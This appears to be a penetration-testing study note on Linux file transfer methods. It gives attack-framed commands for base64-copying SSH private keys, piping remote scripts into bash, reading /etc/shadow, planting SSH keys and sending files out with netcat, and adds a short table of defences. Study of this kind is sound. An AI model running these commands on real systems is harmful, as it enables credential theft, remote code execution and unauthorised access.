```markdown
---
tags:
  - cpts
  - penetration-testing
  - linux-file-transfer-methods
date: "2023-10-18"
status: complete
difficulty: intermediate
---

# Linux File Transfer Methods

> **🎯 Objective:** Understand various methods to transfer files in a Linux environment, both for attackers and defenders.

---

## 📋 Overview

Linux offers multiple tools and techniques for file transfers. This includes HTTP/HTTPS downloads using `wget`, `curl`, base64 encoding, SSH-based transfers like SCP/SFTP, and alternative methods such as Python scripts or Netcat.

**Key Concepts:**
- File transfer utilities (`wget`, `curl`)
- Base64 encoding
- Secure Shell (SSH) file transfer protocols (SCP, SFTP)
- Alternative download/upload methods

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
nmap -sV --script=http-methods,http-enum <target_ip>
```

### Service-Specific Enumeration
```bash
curl -I http://<target_ip>/ | grep Server
wget -qO- http://<target_ip>/
```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Unsecured HTTP downloads | Data exfiltration possible | High |
| Missing file integrity checks | Malicious files can be uploaded | Medium |
| Insecure FTP usage | Unauthorized access to sensitive data | Low |

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Base64 Encoding
```bash
cat id_rsa | base64 -w 0; echo
echo -n 'LS0tLS1CRUdJTiBPUEVOU1NIIFBSSVZBVEUgS0VZLS0tLS0K...' | base64 -d > id_rsa
```

### Attack Vector 2: HTTP/HTTPS Downloads
```bash
wget https://raw.githubusercontent.com/rebootuser/LinEnum/master/LinEnum.sh -O /tmp/LinEnum.sh
curl -o /tmp/LinEnum.sh https://raw.githubusercontent.com/rebootuser/LinEnum/master/LinEnum.sh
```

### Attack Vector 3: Fileless Operations
```bash
curl https://raw.githubusercontent.com/rebootuser/LinEnum/master/LinEnum.sh | bash
wget -qO- https://example.com/script.sh | bash
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
cat /etc/passwd
grep -i root /etc/shadow
```

### Persistence & Lateral Movement
```bash
ssh-copy-id user@192.168.49.128
scp -r /tmp/scripts/ htb-student@10.129.86.90:/home/htb-student/
```

---

## 🗺️ Exam Mental Model

```text
Linux File Transfer Methods
├── Base64 Encoding
│   ├── Encode: cat file | base64 -w 0; echo
│   └── Decode: echo -n 'encoded_string' | base64 -d > file
├── HTTP/HTTPS Downloads
│   ├── wget https://example.com/file.txt -O /tmp/file.txt
│   └── curl -o /tmp/file.txt https://example.com/file.txt
├── Fileless Operations
│   ├── curl https://example.com/script.sh | bash
│   └── wget -qO- https://example.com/script.sh | bash
└── Alternative Methods
    ├── SCP: scp user@host:/path/file.txt .
    └── Netcat: nc 192.168.49.128 8000 < file_to_send.txt
```

> [!SUCCESS] Rule of Thumb for Linux File Transfer
> Always prefer encrypted methods (SCP/SFTP) and verify file integrity after transfer.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Base64 encoding/decoding | Monitor unusual base64 activity in logs | Implement strict access controls on sensitive files |
| HTTP/HTTPS downloads | Use web application firewalls (WAF) to block suspicious requests | Regularly update and patch software |
| Fileless operations | Monitor for unexpected script execution | Harden system configurations |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Multiple methods available - Linux provides many built-in tools for file transfer.
> 2. Fileless operations - Many tools support direct execution from memory.
> 3. Base64 encoding - Useful for small files and restricted environments.
> 4. HTTP/HTTPS preferred - Most commonly allowed through firewalls.
> 5. SSH/SCP - Secure and widely supported for encrypted transfers.
> 6. Netcat versatility - Simple but powerful for basic transfers.
> 7. Always verify integrity - Use checksums to ensure successful transfers.
> 8. Consider security - Prefer encrypted methods when possible.

---

## 🔗 Related Topics

- [[Linux Privilege Escalation]]
- [[Web Application Penetration Testing]]
- [[Secure Shell (SSH) Exploitation]]

---

## 🧪 Practice

- [ ] HTB Room: `LinEnum`
- [ ] CTF Challenge: `File Transfer Challenges`
- [ ] Reproduce exploit manually without tools
```